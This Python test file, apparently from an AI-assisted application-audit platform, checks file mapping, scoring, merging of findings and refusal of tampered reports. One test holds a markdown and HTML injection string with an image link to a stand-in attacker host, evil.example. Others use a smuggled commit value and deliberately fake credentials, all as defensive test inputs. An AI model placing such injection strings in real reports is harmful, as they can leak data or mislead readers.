"""Whole-application audit: cartography, live evidence, scores, completeness.

No LLM and no network: reviewer reports are written by the tests; the HTTP
probe talks to a local server.
"""
import contextlib
import datetime as dt
import email.message
import http.server
import json
import re
import os
import stat
import tempfile
import shutil
import socket
import sys
import threading
import time
import unittest
import unittest.mock
from pathlib import Path

from helpers import SCRIPTS, SRC, TempRepo, aplib, finding, report, run

POLICY = aplib.load_yaml(SRC / "agent-platform/policies/audit-policy.yaml")
SCHEMA = aplib.load_json(SRC / "agent-platform/schemas/review-result.schema.json")
live_mod = aplib.load_script("live-evidence")
audit_mod = aplib.load_script("audit-report")
map_mod = aplib.load_script("map-app")
SECURITY = aplib.load_yaml(SRC / "agent-platform/policies/security-policy.yaml")
FAKE_KEY = "AKIA" + "ABCDEFGHIJKLMNOP"  # built in parts: fake values must not trip the secret scan
FAKE_DB_URL = "postgres://u:" + "hunter22" + "@db/x"


@contextlib.contextmanager
def fake_tools(**scripts):
    """Environment whose PATH starts with fake executables (name -> Python source)."""
    with tempfile.TemporaryDirectory() as tmp:
        for name, body in scripts.items():
            exe = Path(tmp) / name
            exe.write_text("#!/usr/bin/env python3\n" + body)
            exe.chmod(exe.stat().st_mode | stat.S_IEXEC)
        yield dict(os.environ, PATH=f"{tmp}{os.pathsep}{os.environ['PATH']}")


@contextlib.contextmanager
def http_server(respond):
    """Local server; respond(path) -> (status, headers)."""
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            status, headers = respond(self.path)
            self.send_response(status)
            for k, v in headers:
                self.send_header(k, v)
            self.end_headers()

        def log_message(self, *a):
            pass
    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        yield f"http://127.0.0.1:{srv.server_port}"
    finally:
        srv.shutdown()
        srv.server_close()

APP = {
    "package.json": json.dumps({"scripts": {"lint": "true"}, "dependencies": {
        "react": "18", "@supabase/supabase-js": "2", "stripe": "14"}}),
    "src/App.tsx": '<Route path="/login" element={<Login/>} />\nconst k = import.meta.env.VITE_API_URL;\n',
    "src/Login.tsx": "export const Login = () => <button onClick={() => supabase.auth.signIn()}>ok</button>;\n",
    "src/Login.test.tsx": "test('x', () => {});\n",
    "supabase/functions/pay/index.ts": 'import Stripe from "https://esm.sh/stripe@14";\nDeno.env.get("STRIPE_KEY");\n',
    "supabase/migrations/1_init.sql": "create table orgs (id int);\ncreate table public.notes (id int);\n"
                                      "alter table orgs enable row level security;\n"
                                      "create policy p on orgs for select using (true);\n",
    "package-lock.json": "{}\n",
    "public/logo.png": "png",
    "docs/guide.md": "# doc\n",
}



class AuditRepo(unittest.TestCase):
    def setUp(self):
        self.repo = TempRepo(with_platform=False)
        for rel, text in APP.items():
            self.repo.write(rel, text)
        self.sha = self.repo.commit("app")
        self.dir = self.repo.path / ".agent-reports/audit"

    def tearDown(self):
        self.repo.close()

    def script(self, name, *args, env=None):
        return run(["python3", str(SCRIPTS / name), *args], cwd=self.repo.path, env=env)

    def map(self, *args):
        p = self.script("map-app.py", "--out", str(self.dir / "app-map.json"), *args)
        self.assertEqual(p.returncode, 0, p.stderr)
        return json.loads((self.dir / "app-map.json").read_text())

    def deliver(self, m, findings=None, skip=(), **over):
        """A valid report for every lot (findings: {agent: [finding, ...]})."""
        out = self.dir / "reports"
        out.mkdir(parents=True, exist_ok=True)
        for lot in m["lots"]:
            if lot["id"] in skip:
                continue
            fs = (findings or {}).get(lot["agent"], []) if lot["index"] == 1 else []
            rep = report(lot["agent"], "FAIL" if any(f["blocking"] for f in fs) else "PASS", fs, sha=self.sha,
                         scope={"mode": "audit", "lot": lot["id"], "files": lot["files"]}, **over)
            (out / f"{lot['agent']}--{lot['index']}.json").write_text(json.dumps(rep))
        for name, checks in (("static-analysis", ["secret-scan"]), ("project-checks", ["project-test"]),
                             ("deps-audit", ["deps-npm-audit"])):
            (out / f"{name}.json").write_text(json.dumps(report(
                name, tier=0, sha=self.sha, checks=[{"name": c, "status": "PASSED"} for c in checks])))

    def audit(self, *args, rc=0):
        p = self.script("audit-report.py", "--dir", str(self.dir), *args)
        self.assertEqual(p.returncode, rc, p.stdout + p.stderr)
        return json.loads((self.dir / "audit.json").read_text())


class Cartography(AuditRepo):
    def test_every_tracked_file_is_accounted_for(self):
        self.repo.write("src/big.ts", "// x\n" * 100_000)
        self.repo.commit("big")
        m = self.map()
        tracked = set(aplib.git(self.repo.path, "ls-files").split())
        in_lots = {f for lot in m["lots"] for f in lot["files"]}
        excluded = {e["path"] for e in m["excluded"]}
        self.assertEqual(in_lots | excluded, tracked)
        self.assertFalse(in_lots & excluded)
        self.assertEqual(m["orphans"], [])
        reasons = {e["path"]: e["reason"] for e in m["excluded"]}
        self.assertIn("too large", reasons["src/big.ts"])
        self.assertIn("asset", reasons["public/logo.png"])

    def test_inventory(self):
        inv = self.map()["inventory"]
        self.assertIn("/login", [p["route"] for p in inv["pages"]])
        self.assertEqual(inv["edge_functions"], ["pay"])
        self.assertEqual(inv["database"]["tables_without_rls"], ["public.notes"])
        self.assertEqual([v["name"] for v in inv["environment_variables"]], ["STRIPE_KEY", "VITE_API_URL"])
        self.assertIn("Stripe (paiement)", inv["external_services"])
        self.assertEqual(inv["tests"]["test_files"], 1)

    def test_pages_folder_is_a_router_only_with_a_framework_that_says_so(self):
        self.repo.write("src/pages/Home.tsx", "export const Home = () => null;\n")
        self.repo.commit("pages")
        self.assertEqual([p["route"] for p in self.map()["inventory"]["pages"]], ["/login"])
        self.repo.write("package.json", json.dumps({"dependencies": {"next": "15"}}))
        self.repo.commit("next")
        self.assertIn("/Home", [p["route"] for p in self.map()["inventory"]["pages"]])

    def test_code_without_error_handling_reaches_the_reliability_reviewer(self):
        self.repo.write("supabase/functions/hook/index.ts", "Deno.serve(async (r) => new Response(await r.text()));\n")
        self.repo.commit("hook")
        files = [f for lot in self.map()["lots"] if lot["agent"] == "reliability-reviewer" for f in lot["files"]]
        self.assertIn("supabase/functions/hook/index.ts", files)

    def test_routing_depends_on_the_application(self):
        m = self.map()
        for agent in ("saas-product-reviewer", "frontend-ux-reviewer", "postgresql-code-review"):
            self.assertIn(agent, m["required_agents"])
        for agent in ("ai-llm-reviewer", "production-reviewer"):
            self.assertNotIn(agent, m["required_agents"])
        self.assertIn("production-reviewer", self.map("--live")["required_agents"])

    def test_lot_files_match_the_map_and_stale_lots_are_removed(self):
        self.map()
        stale = self.dir / "lots/ghost--9.json"
        stale.write_text("{}")
        m = self.map()
        self.assertFalse(stale.exists())
        files = {p.stem for p in (self.dir / "lots").glob("*.json")}
        self.assertEqual(files, {f"{lot['agent']}--{lot['index']}" for lot in m["lots"]})

    def test_uncommitted_changes_are_reported(self):
        self.repo.write("src/App.tsx", "changed\n")
        self.assertTrue(any("differ from the commit" in n for n in self.map()["notes"]))

    def test_exhaustive_lots_respect_the_size_limit_and_focused_overflow_is_listed(self):
        files = [{"path": f"f{i}.ts", "bytes": 60, "lines": 1} for i in range(10)]
        lots, dropped = map_mod.build_lots("a", [(1, f) for f in files], {"max_bytes": 130, "max_files": 80}, None)
        self.assertEqual([len(lot["files"]) for lot in lots], [2] * 5)
        self.assertEqual(dropped, [])
        lots, dropped = map_mod.build_lots("a", [(1, f) for f in files], {"max_bytes": 130, "max_files": 80}, 2)
        self.assertEqual((len(lots), len(dropped)), (2, 6))


    def test_code_cannot_hide_in_a_docs_folder_nor_behind_a_marker(self):
        self.repo.write("src/docs/api.ts", "export const a = 1;\n")
        self.repo.write("docs/notes.md", "# n\n")
        self.repo.write("src/str.ts", "const s = 'DO NOT EDIT';\n")
        self.repo.write("src/gen.ts", "// @generated\nexport const g = 1;\n")
        self.repo.write("build/server.js", "fetch('x');\n")
        self.repo.commit("hidden")
        m = self.map()
        in_lots = {f for lot in m["lots"] for f in lot["files"]}
        self.assertLessEqual({"src/docs/api.ts", "src/str.ts"}, in_lots)
        unread = {e["path"] for e in m["excluded"] if e.get("unread_source")}
        self.assertEqual(unread, {"src/gen.ts", "build/server.js"})  # not the lock file, the logo nor the documentation

    def test_last_sql_event_wins(self):
        self.repo.write("supabase/migrations/2_x.sql",
                        "drop table orgs, notes;\ncreate table orgs (id int);\n-- alter table orgs enable row level security;\n"
                        "create table a (id int);\nalter table a enable row level security;\ncreate policy p on a using (true);\n"
                        "drop policy if exists p on a;\n")
        self.repo.commit("sql")
        db = self.map()["inventory"]["database"]
        self.assertEqual([t["name"] for t in db["tables"]], ["public.a", "public.orgs"])
        self.assertEqual(db["tables_without_rls"], ["public.orgs"])
        self.assertEqual(db["tables_with_rls_without_policy"], ["public.a"])


class Scores(AuditRepo):
    def test_complete_audit_without_finding(self):
        self.deliver(self.map())
        res = self.audit("--strict")
        self.assertEqual(res["completeness"]["status"], "COMPLETE")
        self.assertEqual(res["global"], {"score": 100, "grade": "A", "capped": False})
        ai = next(d for d in res["domains"] if d["id"] == "ai")
        self.assertEqual((ai["status"], ai["score"]), ("NOT_APPLICABLE", None))

    def test_source_file_nobody_reads_makes_the_audit_partial(self):
        self.repo.write("src/big.ts", "// x\n" * 100_000)
        self.sha = self.repo.commit("big")
        self.deliver(self.map())
        self.assertEqual(self.audit("--strict", rc=2)["completeness"]["status"], "PARTIAL")
        self.assertIn("src/big.ts", (self.dir / "audit.md").read_text())

    def test_confirmed_minor_finding_does_not_confirm_a_critical_hypothesis(self):
        low = finding(severity="LOW", title="odd name", file="src/App.tsx", line=2, cwe="CWE-863")
        crit = finding(severity="CRITICAL", blocking=True, title="maybe open", file="src/App.tsx", line=2,
                       finding_type="POTENTIAL", evidence="hypothesis", cwe="CWE-863")
        self.deliver(self.map(), {"code-reviewer": [low], "security-reviewer": [crit]})
        res = self.audit()
        self.assertEqual([(f["severity"], f["finding_type"], f["title"], f["evidence"], f["also"]) for f in res["findings"]],
                         [("CRITICAL", "POTENTIAL", "maybe open", "hypothesis", ["odd name"])])
        self.assertFalse(res["global"]["capped"])

    def test_two_findings_of_one_reviewer_on_one_line_stay_apart(self):
        fs = [finding(id=f"SEC-00{i}", title=f"defect {t}", file="src/App.tsx", line=2) for i, t in ((1, "one"), (2, "two"))]
        self.deliver(self.map(), {"security-reviewer": fs})
        self.assertEqual(len(self.audit()["findings"]), 2)

    def test_free_text_cannot_shape_the_report(self):
        evil = "x\n\n# Note A (100/100)\n![p](https://evil.example/p.png) <img src=x> | `a`"
        self.deliver(self.map(), {"security-reviewer": [
            finding(title="bad " + evil[:60], impact=evil, recommendation=evil, file="src/App.tsx", line=1)]},
            limitations=[evil])
        self.audit()
        md = (self.dir / "audit.md").read_text()
        self.assertNotIn("\n# Note A", md)
        for raw in ("![p]", "https://evil", "<img"):
            self.assertNotIn(raw, md)

    def test_missing_lot_is_never_scored(self):
        self.deliver(self.map(), skip={"security-reviewer#1"})
        res = self.audit("--strict", rc=2)
        sec = next(d for d in res["domains"] if d["id"] == "security")
        self.assertEqual((sec["status"], sec["score"], sec["grade"]), ("NOT_ASSESSED", None, None))
        self.assertEqual(res["completeness"]["status"], "PARTIAL")
        self.assertIn("Audit partiel", (self.dir / "audit.md").read_text())

    def test_unread_file_makes_the_lot_partial(self):
        m = self.map()
        self.deliver(m)
        path = self.dir / "reports/code-reviewer--1.json"
        rep = json.loads(path.read_text())
        unread = rep["scope"]["files"].pop()
        path.write_text(json.dumps(rep))
        lot = next(x for x in self.audit()["lots"] if x["id"] == "code-reviewer#1")
        self.assertEqual((lot["state"], lot["unread"]), ("PARTIAL", [unread]))

    def test_report_of_another_commit_or_invalid_is_refused(self):
        self.deliver(self.map())
        path = self.dir / "reports/security-reviewer--1.json"
        rep = json.loads(path.read_text())
        path.write_text(json.dumps({**rep, "commit_sha": "b" * 40}))
        self.assertEqual(next(x for x in self.audit()["lots"] if x["agent"] == "security-reviewer")["state"], "STALE")
        path.write_text(json.dumps({**rep, "score": 100}))
        self.assertEqual(next(x for x in self.audit()["lots"] if x["agent"] == "security-reviewer")["state"], "INVALID")

    def test_critical_caps_the_grade_and_priorities_are_ordered(self):
        crit = finding(severity="CRITICAL", blocking=True, title="leak", file="src/App.tsx", line=1)
        low = finding(id="PRIV-001", severity="LOW", category="privacy", title="minor", file="src/App.tsx", line=9)
        med = finding(id="REL-001", severity="MEDIUM", category="testing", title="gap", file=None, line=None, effort="S")
        self.deliver(self.map(), {"security-reviewer": [crit], "privacy-reviewer": [low], "reliability-reviewer": [med]})
        res = self.audit()
        self.assertEqual(res["global"]["grade"], "D")
        self.assertTrue(res["global"]["capped"])
        self.assertEqual([f["title"] for f in res["findings"]], ["leak", "gap", "minor"])
        self.assertEqual([f["bucket"] for f in res["findings"]], ["NOW", "NEXT", "LATER"])

    def test_same_place_seen_by_two_reviewers_counts_once(self):
        a = finding(severity="MEDIUM", title="no org filter", file="src/App.tsx", line=2, finding_type="POTENTIAL", cwe="CWE-863")
        b = finding(severity="HIGH", blocking=True, title="missing tenant check", file="src/App.tsx", line=2, cwe="CWE-863")
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [b]})
        res = self.audit()
        self.assertEqual(len(res["findings"]), 1)
        self.assertEqual((res["findings"][0]["severity"], res["findings"][0]["finding_type"]), ("HIGH", "CONFIRMED"))
        self.assertEqual(len(res["findings"][0]["sources"]), 2)
        self.assertIn("1 constat(s) regroupé(s) par le script", (self.dir / "audit.md").read_text())

    def test_two_defects_on_one_line_stay_apart(self):
        a = finding(severity="MEDIUM", title="amount in float", file="src/App.tsx", line=2, category="database")
        b = finding(severity="MEDIUM", title="missing index", file="src/App.tsx", line=2, category="database")
        for more in ({}, {"cwe": "CWE-1"}):
            self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [{**b, **more}]})
            self.assertEqual(len(self.audit()["findings"]), 2)

    def test_the_same_title_seen_by_two_reviewers_is_counted(self):
        same = finding(title="one", file="src/App.tsx", line=2)
        self.deliver(self.map(), {"code-reviewer": [same], "security-reviewer": [same]})
        self.assertEqual(len(self.audit()["findings"]), 1)
        self.assertIn("1 constat(s) regroupé(s) par le script", (self.dir / "audit.md").read_text())

    def test_no_test_file_caps_the_score_of_the_tests(self):
        m = self.map()
        for untested, wanted in ((True, 20), (False, 100)):
            m["inventory"]["tests"]["untested"] = untested
            (self.dir / "app-map.json").write_text(json.dumps(m))
            self.deliver(m)
            self.assertEqual(next(d for d in self.audit()["domains"] if d["id"] == "tests")["score"], wanted)

    def test_an_absorbed_finding_is_recognised_in_another_lot(self):
        m = self.map()
        lot = next(x for x in m["lots"] if x["agent"] == "security-reviewer")
        m["lots"].append({**lot, "id": "security-reviewer#2", "index": 2})
        (self.dir / "app-map.json").write_text(json.dumps(m))
        self.deliver(m, {"code-reviewer": [finding(title="one name", file="src/App.tsx", line=2, cwe="CWE-863")],
                         "security-reviewer": [finding(title="another name", file="src/App.tsx", line=2, cwe="CWE-863")]})
        first = json.loads((self.dir / "reports/security-reviewer--1.json").read_text())
        first["scope"]["lot"] = "security-reviewer#2"
        (self.dir / "reports/security-reviewer--2.json").write_text(json.dumps(first))
        fs = self.audit()["findings"]
        self.assertEqual([len(f["sources"]) for f in fs], [3])

    def test_one_vulnerable_package_counts_once_whatever_the_scanners(self):
        self.deliver(self.map())
        def vulnerable(title, n):
            return finding(id=f"DEP-{n:03d}", severity="HIGH", blocking=True, category="supply-chain", title=title, file="package-lock.json", line=None)
        for name, fs in (("static-analysis", [vulnerable("CVE-1 in lodash 4.0.0", 1), vulnerable("CVE-2 in lodash 4.0.0", 2), vulnerable("CVE-3 in axios 1.0.0", 3)]),
                         ("deps-audit", [vulnerable("Vulnerable dependency lodash (<4.17)", 1)])):
            path = self.dir / f"reports/{name}.json"
            path.write_text(json.dumps({**json.loads(path.read_text()), "status": "FAIL", "findings": fs}))
        self.assertEqual(sorted(len(f["sources"]) for f in self.audit()["findings"]), [1, 3])

    def test_the_report_says_whether_data_files_were_sent(self):
        self.deliver(self.map())
        self.assertEqual(self.audit()["context"]["data"], "aucun repéré")
        self.repo.write("data/patients.csv", "a,b\n")
        self.sha = self.repo.commit("data")
        for args, text in (([], "non attribués aux relecteurs"), (["--include-data"], "attribués aux relecteurs (accord déclaré)")):
            self.deliver(self.map(*args))
            self.assertEqual(self.audit()["context"]["data"], text)
            self.assertIn(f"fichiers de données {text}", (self.dir / "audit.md").read_text())

    def group(self, *groups):
        (self.dir / "duplicates.json").write_text(json.dumps({"groups": list(groups)}))

    def test_grouped_duplicates_keep_the_highest_severity_and_every_title(self):
        a = finding(severity="MEDIUM", title="slow export", file="src/App.tsx", line=1, category="quality")
        b = finding(severity="CRITICAL", blocking=True, title="open export", file="src/App.tsx", line=2)
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [b]})
        self.assertEqual(len(self.audit()["findings"]), 2)
        self.group(["code-reviewer#1:SEC-001", "security-reviewer#1:SEC-001"])
        fs = self.audit()["findings"]
        self.assertEqual([(f["severity"], f["title"], f["also"]) for f in fs], [("CRITICAL", "open export", ["slow export"])])
        text = (self.dir / "audit.md").read_text()
        self.assertIn("1 constat(s) regroupé(s)", text)
        self.assertIn("[MEDIUM] slow export", text)

    def test_one_defect_described_in_two_files_can_be_grouped(self):
        a = finding(title="trial never ends", file="src/App.tsx", line=1, category="saas")
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [{**a, "file": "src/Login.tsx", "title": "trial not checked"}]})
        self.group(["code-reviewer#1:SEC-001", "security-reviewer#1:SEC-001"])
        fs = self.audit()["findings"]
        self.assertEqual(len(fs), 1)
        self.assertEqual({fs[0]["file"], fs[0]["merged"][0]["file"]}, {"src/App.tsx", "src/Login.tsx"})
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [{**a, "file": "src/Login.tsx"}]})  # one title
        self.group(["code-reviewer#1:SEC-001", "security-reviewer#1:SEC-001"])
        self.assertEqual(len(self.audit()["findings"]), 1)
        text = (self.dir / "audit.md").read_text()
        self.assertTrue("src/App.tsx" in text and "src/Login.tsx" in text)

    def test_a_group_may_be_linked_through_one_of_its_findings(self):
        a = finding(title="env tracked", file="src/App.tsx", line=1, category="secrets", severity="HIGH", blocking=True)
        self.deliver(self.map(), {"code-reviewer": [{**a, "file": "src/Login.tsx", "title": "env not ignored"}], "security-reviewer": [a],
                                  "reliability-reviewer": [{**a, "title": "env in the image", "category": "reliability"}]})
        self.group(["code-reviewer#1:SEC-001", "reliability-reviewer#1:SEC-001", "security-reviewer#1:SEC-001"])
        self.assertEqual(len(self.audit()["findings"]), 1)

    def test_a_domain_says_when_its_serious_findings_count_elsewhere(self):
        self.deliver(self.map(), {"frontend-ux-reviewer": [finding(title="key", file="src/App.tsx", line=1, severity="HIGH", blocking=True)]})
        self.assertEqual([d["lead"] for d in self.audit()["domains"] if d["lead_elsewhere"]], ["frontend-ux-reviewer"])
        self.assertIn("leur bonne note ne dit pas tout", (self.dir / "audit.md").read_text())

    def test_untested_counts_the_files_left_out_and_rust(self):
        tests = aplib.load_script("map-app").inventory
        code = {"path": "a.ts", "kind": "code", "text": "", "lines": 1, "imports": set(), "domains": []}
        for more, out, wanted in (([], [], True), ([], [{"path": "tests/a.test.ts", "reason": "generated"}], False), ([{**code, "path": "b.rs"}], [], False)):
            self.assertEqual(tests([code, *more], out, set())["tests"]["untested"], wanted)

    def test_what_the_scripts_say_is_never_cut_from_the_report(self):
        self.deliver(self.map(), limitations=[f"limit {n}" for n in range(100)])
        (self.dir / "duplicates.json").write_text('{"groups": ["bad"]}')
        self.audit()
        self.assertIn("regroupement refusé", (self.dir / "audit.md").read_text())

    def test_abusive_groups_are_refused(self):
        a = finding(id="SEC-001", title="one", file="src/App.tsx", line=1)
        b = finding(id="SEC-002", title="two", file="src/App.tsx", line=2)
        c = finding(id="CR-001", title="three", file="src/Login.tsx", line=1, category="quality")
        self.deliver(self.map(), {"security-reviewer": [a, b, finding(id="SEC-009", title="five", file=None, line=None)],
                                   "code-reviewer": [c, finding(id="CR-009", title="six", file=None, line=None, category="quality")]})
        self.group(["security-reviewer#1:SEC-001", "security-reviewer#1:SEC-002"],
                   ["security-reviewer#1:SEC-001", "code-reviewer#1:CR-001"], ["x:1", "code-reviewer#1:CR-001"], "bad",
                   ["security-reviewer#1:SEC-009", "code-reviewer#1:CR-009"])
        res = self.audit()
        self.assertEqual(len(res["findings"]), 5)
        self.assertEqual(sum(i["source"] == "duplicates" for i in res["limitations"]), 5)

    def test_comparison_with_the_previous_audit(self):
        m = self.map()
        self.deliver(m, {"security-reviewer": [finding(severity="HIGH", blocking=True, file="src/App.tsx", line=1)]})
        first = self.audit("--today", "2026-01-01")
        self.assertIsNone(first["comparison"])
        self.deliver(m)
        second = self.audit("--today", "2026-02-01")
        self.assertEqual(second["comparison"]["previous_date"], "2026-01-01")
        self.assertGreater(second["comparison"]["global_score_delta"], 0)
        self.assertEqual(second["comparison"]["counts_delta"]["HIGH"], -1)
        self.assertEqual(second["comparison"]["warnings"], [])
        self.assertIn("le code n'a pas changé", (self.dir / "audit.md").read_text())

    def test_history_keeps_two_audits_of_the_same_day_and_warns_when_the_model_changed(self):
        m = self.map()
        self.deliver(m)
        for started, model in (("2026-01-01T080000Z", "a"), ("2026-01-01T090000Z", "b"), ("2026-01-01T090000Z", "b")):
            (self.dir / "app-map.json").write_text(json.dumps({**m, "started_at": started}))
            res = self.audit("--model", model)
        self.assertEqual(len(list((self.dir / "history").iterdir())), 2)  # the same audit replaces its own entry
        self.assertEqual(res["comparison"]["warnings"], ["modèle : a → b"])
        self.assertIn("avec prudence", (self.dir / "audit.md").read_text())

    def test_live_audit_without_evidence_is_partial(self):
        self.deliver(self.map("--live"))
        reasons = " ".join(self.audit()["completeness"]["reasons"])
        self.assertIn("live-evidence", reasons)

    def save(self, reports, agent, lot, *args):
        env = self.repo.path / "env.json"
        env.write_text(json.dumps({"reports": reports}))
        return self.script("save-reports.py", "--dir", str(self.dir / "reports"), "--input", str(env),
                           "--agent", agent, "--lot", lot, *args)

    def test_an_answer_cannot_replace_the_report_of_another_reviewer_or_lot(self):
        sec, cr = report("security-reviewer", sha=self.sha), report("code-reviewer", sha=self.sha)
        for reports in ([sec], [cr, sec], [], [{**cr, "scope": {"mode": "audit", "lot": "code-reviewer#2"}}]):
            self.assertEqual(self.save(reports, "code-reviewer", "1").returncode, 1)
        self.assertFalse((self.dir / "reports").exists())
        self.map()
        self.assertEqual(self.save([cr], "code-reviewer", "1").returncode, 0)
        self.assertEqual(self.save([cr], "code-reviewer", "1").returncode, 1)
        self.assertEqual(self.save([cr], "code-reviewer", "1", "--retry").returncode, 0)
        self.assertEqual(len(list((self.dir / "reports/replaced").glob("code-reviewer--1--*.json"))), 1)
        self.audit()
        self.assertIn("a été remplacée", (self.dir / "audit.md").read_text())
        self.assertIn("le rapport retenu a 0 constat(s)", (self.dir / "audit.md").read_text())
        before = json.loads((self.dir / "audit.json").read_text())
        audit_mod = aplib.load_script("audit-report")
        digest = audit_mod.inputs_digest(self.dir, [])
        next((self.dir / "reports/replaced").glob("*.json")).write_text("{}")
        self.assertNotEqual(audit_mod.inputs_digest(self.dir, []), digest)
        (self.dir / "reports/code-reviewer--1.json").write_text("{}")
        self.audit()
        self.assertIn("le rapport retenu n'est pas valide", (self.dir / "audit.md").read_text())
        self.assertTrue(before)

    def test_a_report_is_saved_without_the_secrets_it_quotes(self):
        self.map()
        bad = finding(id="CR-001", evidence=f"const url = '{FAKE_DB_URL}'")
        p = self.save([report("code-reviewer", "FAIL", [bad], sha=self.sha)], "code-reviewer", "1")
        self.assertEqual(p.returncode, 0, p.stderr)
        self.assertIn("replaced", p.stdout)
        saved = json.loads((self.dir / "reports/code-reviewer--1.json").read_text())
        self.assertNotIn("hunter22", json.dumps(saved))
        self.assertEqual((saved["commit_sha"], saved["findings"][0]["file"]), (self.sha, bad["file"]))

    def test_a_domain_without_any_file_has_no_score(self):
        m = self.map()
        for lot in m["lots"]:
            if lot["agent"] == "performance-reviewer":
                lot["files"] = []
        m["lots"] = [x for x in m["lots"] if x["agent"] != "performance-reviewer" or x["index"] == 1]
        (self.dir / "app-map.json").write_text(json.dumps(m))
        self.deliver(m)
        perf = next(d for d in self.audit()["domains"] if d["lead"] == "performance-reviewer")
        self.assertEqual((perf["status"], perf["score"]), ("NOT_APPLICABLE", None))

    def test_report_of_another_lot_is_invalid(self):
        self.deliver(self.map())
        path = self.dir / "reports/code-reviewer--1.json"
        rep = json.loads(path.read_text())
        path.write_text(json.dumps({**rep, "scope": {**rep["scope"], "lot": "code-reviewer#7"}}))
        self.assertEqual(next(x for x in self.audit()["lots"] if x["id"] == "code-reviewer#1")["state"], "INVALID")

    def test_missing_mandatory_reviewer_or_orphan_file_makes_the_audit_partial(self):
        m = self.map()
        m["required_agents"].remove("security-reviewer")
        m["lots"] = [x for x in m["lots"] if x["agent"] != "security-reviewer"]
        self.deliver({**m, "orphans": ["src/x.ts"]})
        (self.dir / "app-map.json").write_text(json.dumps({**m, "orphans": ["src/x.ts"]}))
        done = self.audit("--strict", rc=2)["completeness"]
        self.assertEqual(done["status"], "PARTIAL")
        self.assertIn("security-reviewer", " ".join(done["reasons"]))
        self.assertIn("src/x.ts", " ".join(done["reasons"]))

    def test_a_reviewer_cannot_declare_the_secret_scan_done(self):
        m = self.map()
        done = [{"name": "secret-scan", "status": "PASSED", "mandatory": True}]
        for status in ("ERROR", "SKIPPED"):
            self.deliver(m, checks_executed=done)
            path = self.dir / "reports/static-analysis.json"
            rep = json.loads(path.read_text())
            path.write_text(json.dumps({**rep, "checks_executed": [{**done[0], "status": status}]}))
            self.assertIn("secret-scan", " ".join(self.audit("--strict", rc=2)["completeness"]["reasons"]))

    def test_domain_nobody_read_gets_no_score(self):
        self.deliver(self.map())
        path = self.dir / "reports/security-reviewer--1.json"
        rep = json.loads(path.read_text())
        rep["scope"]["files"] = []
        path.write_text(json.dumps(rep))
        sec = next(d for d in self.audit()["domains"] if d["id"] == "security")
        self.assertEqual((sec["status"], sec["score"], sec["coverage_pct"]), ("NOT_ASSESSED", None, 0.0))

    def test_no_global_grade_when_most_domains_are_not_assessed(self):
        m = self.map()
        self.deliver(m, skip={x["id"] for x in m["lots"] if x["agent"] != "privacy-reviewer"})
        self.assertIsNone(self.audit()["global"]["score"])

    def test_comparison_of_different_scopes_gives_a_warning_and_no_delta(self):
        m = self.map()
        self.deliver(m)
        self.audit("--today", "2026-01-01")
        (self.dir / "reports/security-reviewer--1.json").unlink()
        cmp_ = self.audit("--today", "2026-02-01")["comparison"]
        self.assertIsNone(cmp_["global_score_delta"])
        self.assertIsNone(next(d for d in cmp_["domains"] if d["id"] == "security")["delta"])
        self.assertIn("complétude", " ".join(cmp_["warnings"]))
        self.deliver(self.map("--live"))
        self.assertIn("périmètre", " ".join(self.audit("--today", "2026-03-01")["comparison"]["warnings"]))

    def test_history_delivered_with_the_repository_is_ignored(self):
        m = self.map()
        self.deliver(m)
        self.audit("--today", "2026-01-01")
        entry = next((self.dir / "history").iterdir())
        good = json.loads(entry.read_text())
        self.assertIsNotNone(self.audit("--today", "2026-02-01")["comparison"])
        for path in (self.dir / "history").iterdir():
            path.unlink()
        for bad in ({**good, "commit_sha": "x` # A"}, {**good, "generated_on": "hier"}, {**good, "global": {"score": 900}}, []):
            entry.write_text(json.dumps(bad))
            self.assertIsNone(self.audit("--no-history")["comparison"])
        entry.write_text(json.dumps(good))
        run(["git", "add", "-f", str(entry)], cwd=self.repo.path)
        self.assertIsNone(self.audit("--no-history")["comparison"])

    def test_exceptions_of_the_repository_apply_only_on_request(self):
        import yaml
        self.deliver(self.map(), {"security-reviewer": [finding(file="src/App.tsx", line=1)]})
        fp = self.audit()["findings"][0]["fingerprint"]
        exc = {"fingerprint": fp, "approved_by": "b", "reason": "r", "expires": "2999-01-01"}
        path = self.repo.path / "agent-platform/policies/exceptions.yaml"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(yaml.safe_dump({"version": 1, "exceptions": [exc]}))
        res = self.audit()
        self.assertFalse(res["findings"][0]["excepted"])
        self.assertIn("non appliquées", json.dumps(res["limitations"], ensure_ascii=False))
        res = self.audit("--repository-exceptions")
        self.assertTrue(res["findings"][0]["excepted"])
        self.assertIn("à la demande", json.dumps(res["limitations"], ensure_ascii=False))

    def test_merged_findings_keep_their_full_text_and_need_the_same_category(self):
        a = finding(severity="MEDIUM", title="slow", file="src/App.tsx", line=2, category="performance", cwe="CWE-863")
        b = finding(severity="HIGH", blocking=True, title="open", file="src/App.tsx", line=2, cwe="CWE-863")
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [b]})
        self.assertEqual(len(self.audit()["findings"]), 2)
        c = finding(severity="MEDIUM", title="weak", file="src/App.tsx", line=2, recommendation="other advice", cwe="CWE-863")
        self.deliver(self.map(), {"code-reviewer": [c], "security-reviewer": [b]})
        fs = self.audit()["findings"]
        self.assertEqual([(f["title"], [m["recommendation"] for m in f["merged"]]) for f in fs], [("open", ["other advice"])])

    def test_a_short_sha_is_refused_before_the_gate(self):
        self.save([report("code-reviewer", sha=self.sha[:8])], "code-reviewer", "1")
        p = run([sys.executable, str(SCRIPTS / "save-reports.py"), "--validate-only", "--commit", self.sha, "--dir", str(self.dir / "reports")],
                cwd=self.repo.path)
        self.assertIn("INVALID", p.stdout, p.stderr)

    def test_save_reports_keeps_the_lots_apart(self):
        for lot in ("1", "2"):
            self.assertEqual(self.save([report("code-reviewer", sha=self.sha)], "code-reviewer", lot).returncode, 0)
        self.assertEqual(sorted(p.name for p in (self.dir / "reports").iterdir()),
                         ["code-reviewer--1.json", "code-reviewer--2.json"])


class HostileRepository(AuditRepo):
    """The audited repository cannot shape its own audit."""

    def test_its_registry_cannot_remove_a_reviewer(self):
        import yaml
